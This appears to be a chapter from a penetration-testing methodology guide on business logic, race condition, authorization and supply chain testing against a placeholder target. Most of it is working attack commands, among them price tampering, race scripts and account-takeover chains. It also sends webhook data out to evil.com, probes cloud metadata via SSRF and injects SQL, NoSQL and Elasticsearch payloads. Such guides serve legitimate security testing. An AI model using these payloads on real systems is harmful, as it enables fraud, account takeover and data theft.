# Chapter 7: Business Logic & Supply Chain

## Phase Overview

- **When**: Day 5-7 - After automated scanning complete (Chapters 5-6)
- **Prerequisites**: Full application understanding, auth profiles, API specs, user workflows mapped
- **Time**: 4-16 hours (highly manual, context-dependent)
- **Deliverables**:
  - Business logic flaw PoCs with workflow diagrams
  - Race condition exploits
  - Supply chain compromise evidence
  - API abuse demonstrations
  - Authorization bypass chains

> **🔗 Handoff**: Consumes Chapter 5 authz/bola findings, Chapter 6 client-side flaws. Feeds Chapter 11 (attack paths), Chapter 12 (findings).

---

## 7.1 Business Logic Testing Framework

### Quick Reference

| Test Category | CLI Command | Manual Required |
|---------------|-------------|-----------------|
| Workflow bypass | N/A (manual) | Yes |
| Race conditions | `tasks execute --race` | Partial |
| IDOR/BOLA chains | `security api-bola` | Yes |
| State manipulation | N/A (manual) | Yes |
| Business constraints | N/A (manual) | Yes |
| Supply chain | `dependency analyze` | Yes |
| API abuse | `api-testing` + manual | Yes |
| Feature misuse | N/A (manual) | Yes |

---

## 7.2 Workflow Bypass Testing

### Map Business Workflows

```bash
# Export API endpoints with workflows
enumerator endpoints list --program 1 --db scanner.db --format json > endpoints.json

# Group by workflow
python3 -c "
import json
data = json.load(open('endpoints.json'))
workflows = {}
for ep in data:
    wf = ep.get('workflow', 'unknown')
    workflows.setdefault(wf, []).append(ep)
for wf, eps in workflows.items():
    print(f'{wf}: {len(eps)} endpoints')
"
```

### Common Bypass Patterns

| Pattern | Description | Test |
|---------|-------------|------|
| **Step skipping** | Direct call to step N without completing 1..N-1 | Call `/checkout/confirm` without `/checkout/shipping` |
| **Parameter tampering** | Modify hidden/readonly fields | Change `price=0` in order submit |
| **State confusion** | Reuse tokens across contexts | Use password reset token for email change |
| **Force browsing** | Access unauthorized URLs | `/admin/delete-user?id=123` as regular user |
| **Replay attacks** | Reuse signed requests | Replay payment confirmation |

### Workflow Bypass PoC Template

```bash
# 1. Normal flow
curl -X POST https://app.examplecorp.com/api/v1/cart/add \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"product_id": 1, "quantity": 1}'

curl -X POST https://app.examplecorp.com/api/v1/checkout/shipping \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"address_id": 5}'

# 2. Bypass: Direct to payment
curl -X POST https://app.examplecorp.com/api/v1/checkout/payment \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"payment_method_id": 3, "amount": 0}'  # PRICE TAMPERING
```

---

## 7.3 Race Condition Testing

### CLI-Assisted Race Testing

```bash
# Create race condition task
enumerator tasks create --name "race-condition-checkout" \
  --type race-condition \
  --target https://api.examplecorp.com \
  --program 1 \
  --config '{
    "endpoint": "/api/v1/checkout/confirm",
    "method": "POST",
    "headers": {"Authorization": "Bearer {{TOKEN}}"},
    "body": {"cart_id": "{{CART_ID}}", "promo_code": "SAVE50"},
    "concurrency": 50,
    "iterations": 100
  }' \
  --db scanner.db
```

### Execute Race Test

```bash
enumerator tasks execute --id race-condition-checkout --db scanner.db
```

Output:
```
[green]Race condition test complete[/green]
  Total requests: 5,000 (50 concurrent × 100 iterations)
  Success: 4,987
  Errors: 13
  
  Race condition DETECTED:
    Promo code "SAVE50" applied 47 times (should be 1)
    Total discount: $2,350 (expected: $50)
    
  Root cause: Non-atomic promo validation + application
  Affected: All promo code endpoints
```

### Manual Race Testing (Burp Suite / Custom)

```python
# race_test.py
import asyncio
import aiohttp

async def race_checkout(session, cart_id, token):
    async with session.post(
        'https://api.examplecorp.com/api/v1/checkout/confirm',
        headers={'Authorization': f'Bearer {token}'},
        json={'cart_id': cart_id, 'promo_code': 'SAVE50'}
    ) as resp:
        return await resp.json()

async def main():
    token = "YOUR_TOKEN"
    cart_id = "CART_123"
    
    connector = aiohttp.TCPConnector(limit=100)
    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [race_checkout(session, cart_id, token) for _ in range(100)]
        results = await asyncio.gather(*tasks)
        
        success = sum(1 for r in results if r.get('promo_applied'))
        print(f"Promo applied {success}/100 times")

asyncio.run(main())
```

---

## 7.4 IDOR/BOLA Chains

### From Automated Findings to Chains

```bash
# Get BOLA findings
enumerator findings list --program 1 --category api-bola --db scanner.db

# Output: 3 findings
#   Finding 1: GET /api/v1/users/{id}/orders - IDOR
#   Finding 2: PUT /api/v1/accounts/{id} - BOLA
#   Finding 3: DELETE /api/v1/documents/{id} - BOLA
```

### Chain Building

```bash
# Test chaining: User A's order → User B's account → User C's documents
# 1. Get User B's account ID via User A's orders
curl -H "Authorization: Bearer $TOKEN_A" \
  https://api.examplecorp.com/api/v1/users/2/orders
# Response includes: {"account_id": "acc_456"}

# 2. Use account_id to access account (BOLA)
curl -X PUT -H "Authorization: Bearer $TOKEN_A" \
  https://api.examplecorp.com/api/v1/accounts/acc_456 \
  -d '{"email": "attacker@evil.com"}'

# 3. Chain to documents
curl -X DELETE -H "Authorization: Bearer $TOKEN_A" \
  https://api.examplecorp.com/api/v1/documents/doc_789
```

---

## 7.5 State Manipulation Attacks

### Parameter Pollution

```bash
# Test HPP (HTTP Parameter Pollution)
curl "https://api.examplecorp.com/api/v1/users?role=user&role=admin"
curl -X POST "https://api.examplecorp.com/api/v1/users" \
  -d "role=user&role=admin&email=attacker@evil.com"

# Array injection
curl -X POST "https://api.examplecorp.com/api/v1/orders" \
  -H "Content-Type: application/json" \
  -d '{"items": [{"id": 1}, {"id": 2}], "items": [{"id": 999, "price": 0}]}'
```

### Session/State Confusion

```bash
# 1. Login as user A, get session
TOKEN_A=$(curl -X POST https://api.examplecorp.com/auth/login \
  -d '{"email": "userA@corp.com", "password": "pass"}' | jq -r .token)

# 2. Initiate password reset for user B
curl -X POST https://api.examplecorp.com/auth/password/reset \
  -d '{"email": "userB@corp.com"}'

# 3. Use reset token with user A's session
RESET_TOKEN="reset_token_from_email"
curl -X POST https://api.examplecorp.com/auth/password/confirm \
  -H "Authorization: Bearer $TOKEN_A" \
  -d '{"token": "'$RESET_TOKEN'", "password": "newpass"}'
# If successful: User A changed User B's password
```

### Mass Assignment

```bash
# From Chapter 5 finding
# Test additional fields
curl -X PUT https://api.examplecorp.com/api/v1/profile \
  -H "Authorization: Bearer $TOKEN" \
  -d '{
    "name": "Attacker",
    "email": "attacker@evil.com",
    "role": "admin",           # Hidden field
    "is_active": true,         # Hidden field
    "credit_limit": 999999,    # Hidden field
    "api_key": "custom-key"    # Hidden field
  }'
```

---

## 7.6 Business Constraint Bypass

### Negative Testing

| Constraint | Bypass Test | Expected Block |
|------------|-------------|----------------|
| Quantity > 0 | `quantity: -1` | Reject |
| Price ≥ 0 | `price: -100` | Reject |
| Max 10 items | `quantity: 999` | Reject/Cap |
| One coupon/order | Apply 2 coupons | Reject 2nd |
| Unique email | Register duplicate | Reject |
| Password complexity | `password: "123"` | Reject |
| Rate limits | 1000 req/min | Throttle |

### Coupon/Discount Abuse

```bash
# Stack coupons
curl -X POST https://api.examplecorp.com/api/v1/checkout/coupon \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"code": "SAVE10"}'

curl -X POST https://api.examplecorp.com/api/v1/checkout/coupon \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"code": "SAVE20"}'

curl -X POST https://api.examplecorp.com/api/v1/checkout/coupon \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"code": "SAVE50"}'
# Check if all 3 apply (80% off)

# Reuse single-use coupon
for i in {1..10}; do
  curl -X POST https://api.examplecorp.com/api/v1/checkout/coupon \
    -H "Authorization: Bearer $TOKEN" \
    -d '{"code": "ONETIME123"}'
done
```

### Gift Card / Credit Abuse

```bash
# Check gift card balance without auth
curl https://api.examplecorp.com/api/v1/giftcards/GC-12345/balance

# Transfer between accounts
curl -X POST https://api.examplecorp.com/api/v1/giftcards/transfer \
  -H "Authorization: Bearer $TOKEN_A" \
  -d '{"code": "GC-12345", "to_email": "attacker@evil.com"}'

# Race condition on balance check
# (See race condition section)
```

---

## 7.7 Supply Chain Security

### Dependency Analysis

```bash
# Analyze project dependencies
enumerator dependency analyze --target ./app --program 1 --db scanner.db
```

Output:
```
[green]Dependency analysis complete[/green]
  Total dependencies: 247 (direct: 23, transitive: 224)
  
  Vulnerabilities:
    [red]CRITICAL[/red] lodash@4.17.15 - Prototype Pollution (CVE-2021-23337)
    [red]HIGH[/red] axios@0.21.1 - SSRF via redirect (CVE-2021-3749)
    [yellow]MEDIUM[/red] moment@2.29.1 - ReDoS (CVE-2022-23463)
    [yellow]MEDIUM[/red] webpack@4.44.2 - Path traversal (CVE-2021-20074)
  
  License issues:
    GPL-3.0: 3 packages (copyleft risk)
    AGPL-3.0: 1 package (network copyleft)
  
  Supply chain risks:
    - 12 packages from unverified publishers
    - 5 packages with typosquatting names
    - 2 packages with compromised maintainer accounts
```

### NPM/PyPI/Maven Specific Checks

```bash
# NPM audit (if package.json exists)
cd /path/to/app && npm audit --json > npm-audit.json

# PyPI safety check
pip-audit --format json > pypi-audit.json

# Maven OWASP dependency check
mvn org.owasp:dependency-check-maven:check
```

### Malicious Package Detection

```bash
# Check for suspicious patterns in node_modules
find node_modules -name "package.json" -exec jq -r '
  select(.scripts and (.scripts.preinstall or .scripts.postinstall or .scripts.install))
  | "\(.name)@\(.version): \(.scripts.preinstall // .scripts.postinstall // .scripts.install)"
' {} \;

# Check for obfuscated code
find node_modules -name "*.js" -exec grep -l "eval\|Function\|atob\|btoa" {} \; | head -20
```

### Container Image Analysis

```bash
# Scan container image
enumerator container scan --image examplecorp/app:v1.2.3 --program 1 --db scanner.db
```

Output:
```
[green]Container scan complete[/green]
  Base image: node:18-alpine (CVE-2023-XXXX: 2 high)
  Layers: 14
  Packages: 156
  
  Vulnerabilities:
    [red]HIGH[/red] openssl@3.0.8 - CVE-2023-XXXX
    [red]HIGH[/red] zlib@1.2.13 - CVE-2023-XXXX
  
  Secrets found:
    - /app/.env: AWS_SECRET_ACCESS_KEY
    - /app/config/prod.json: DB_PASSWORD
  
  Misconfigurations:
    - Running as root (USER not set)
    - No HEALTHCHECK
    - Exposed port 22 (SSH)
```

---

## 7.8 API Abuse & Logic Flaws

### GraphQL Business Logic

```bash
# Test query complexity bypass
# Normal query cost: 10
# Bypass: alias same field 1000x
curl -X POST https://api.examplecorp.com/graphql \
  -H "Authorization: Bearer $TOKEN" \
  -d '{
    "query": "query { 
      user(id: 1) { 
        a1: orders { id } 
        a2: orders { id } 
        a3: orders { id } 
        ... 
        a1000: orders { id } 
      } 
    }"
  }'
```

### REST API Pagination Abuse

```bash
# Mass data extraction via pagination
for offset in $(seq 0 100 10000); do
  curl "https://api.examplecorp.com/api/v1/users?limit=100&offset=$offset" \
    -H "Authorization: Bearer $TOKEN" >> all_users.json
done
# If no rate limit: full user database extracted
```

### Webhook Abuse

```bash
# Register malicious webhook
curl -X POST https://api.examplecorp.com/api/v1/webhooks \
  -H "Authorization: Bearer $TOKEN" \
  -d '{
    "url": "https://evil.com/webhook",
    "events": ["order.created", "user.updated", "payment.completed"],
    "secret": "attacker-controlled"
  }'

# Test SSRF via webhook
curl -X POST https://api.examplecorp.com/api/v1/webhooks \
  -H "Authorization: Bearer $TOKEN" \
  -d '{
    "url": "http://169.254.169.254/latest/meta-data/",
    "events": ["test"]
  }'
```

---

## 7.9 Feature Misuse

### File Upload Business Logic

```bash
# Upload avatar → use as stored XSS
curl -X POST https://api.examplecorp.com/api/v1/upload/avatar \
  -H "Authorization: Bearer $TOKEN" \
  -F "file=@shell.jpg"  # shell.jpg contains <script>alert(1)</script>

# Check if served with correct Content-Type
curl -I https://cdn.examplecorp.com/uploads/avatar_shell.jpg
# Content-Type: image/jpeg (good) vs text/html (bad)

# Path traversal in filename
curl -X POST https://api.examplecorp.com/api/v1/upload/document \
  -H "Authorization: Bearer $TOKEN" \
  -F "file=@../../etc/passwd"
```

### Export/Import Features

```bash
# Export all data (GDPR)
curl -X POST https://api.examplecorp.com/api/v1/export \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"format": "json", "include": "all"}'

# Import crafted data
curl -X POST https://api.examplecorp.com/api/v1/import \
  -H "Authorization: Bearer $TOKEN" \
  -F "file=@malicious_import.json"
# malicious_import.json: {"users": [{"id": 1, "role": "admin"}]}
```

### Search/Filter Abuse

```bash
# SQL injection in search
curl "https://api.examplecorp.com/api/v1/search?q=test' UNION SELECT password FROM users--"

# NoSQL injection in filter
curl -X POST https://api.examplecorp.com/api/v1/users/filter \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"filter": {"$where": "this.password.match(/admin/)"}}'

# Elasticsearch query DSL injection
curl -X POST https://api.examplecorp.com/api/v1/search \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"query": {"script_script": {"script": "java.lang.Runtime.getRuntime().exec(\"id\")"}}}'
```

---

## 7.10 Complete Business Logic Testing Workflow

```bash
#!/bin/bash
# business_logic_testing.sh

TARGET=https://api.examplecorp.com
PROGRAM=1
DB=scanner.db

echo "[+] Dependency analysis..."
enumerator dependency analyze --target ./app --program $PROGRAM --db $DB

echo "[+] Container scan..."
enumerator container scan --image examplecorp/app:latest --program $PROGRAM --db $DB

echo "[+] API BOLA findings (from Ch 5)..."
enumerator findings list --program $PROGRAM --category api-bola --db $DB

echo "[+] AuthZ findings (from Ch 5)..."
enumerator findings list --program $PROGRAM --category authz --db $DB

echo "[+] Manual workflow testing..."
echo "  - Test step skipping in checkout flow"
echo "  - Test parameter tampering (price, quantity)"
echo "  - Test state confusion (password reset, email change)"
echo "  - Test coupon stacking"
echo "  - Test gift card transfer"
echo "  - Test file upload XSS"
echo "  - Test export/import manipulation"
echo "  - Test search/filter injection"

echo "[+] Race condition testing..."
enumerator tasks create --name "race-checkout" \
  --type race-condition \
  --target $TARGET \
  --program $PROGRAM \
  --config '{"endpoint": "/api/v1/checkout/confirm", "concurrency": 50}' \
  --db $DB

enumerator tasks execute --id race-checkout --db $DB
```

---

## 7.11 Pro Tips & Gotchas

> **⚡ Pro Tip**: Business logic flaws **require deep app knowledge**. Spend Day 1 mapping workflows.

> **⚡ Pro Tip**: Race conditions **need high concurrency** (50+). Use `tasks execute` or custom scripts.

> **⚡ Pro Tip**: Chain findings: **BOLA + IDOR + AuthZ = account takeover**.

> **⚠️ Gotcha**: Automated scanners **miss 90% of business logic flaws**. Manual testing essential.

> **⚠️ Gotcha**: Supply chain scans **only catch known CVEs**. Check for typosquatting, compromised maintainers.

> **⚠️ Gotcha**: Container scans **need the actual production image**, not dev image.

> **⚠️ Gotcha**: GraphQL complexity **may be calculated differently** than REST. Test both.

> **🔗 Handoff**: Chapter 11 (Attack Paths) consumes:
> - Workflow bypasses → privilege escalation paths
> - Race conditions → TOCTOU attack chains
> - Supply chain → initial access vectors
> - API abuse → data exfiltration paths
> - Feature misuse → persistence mechanisms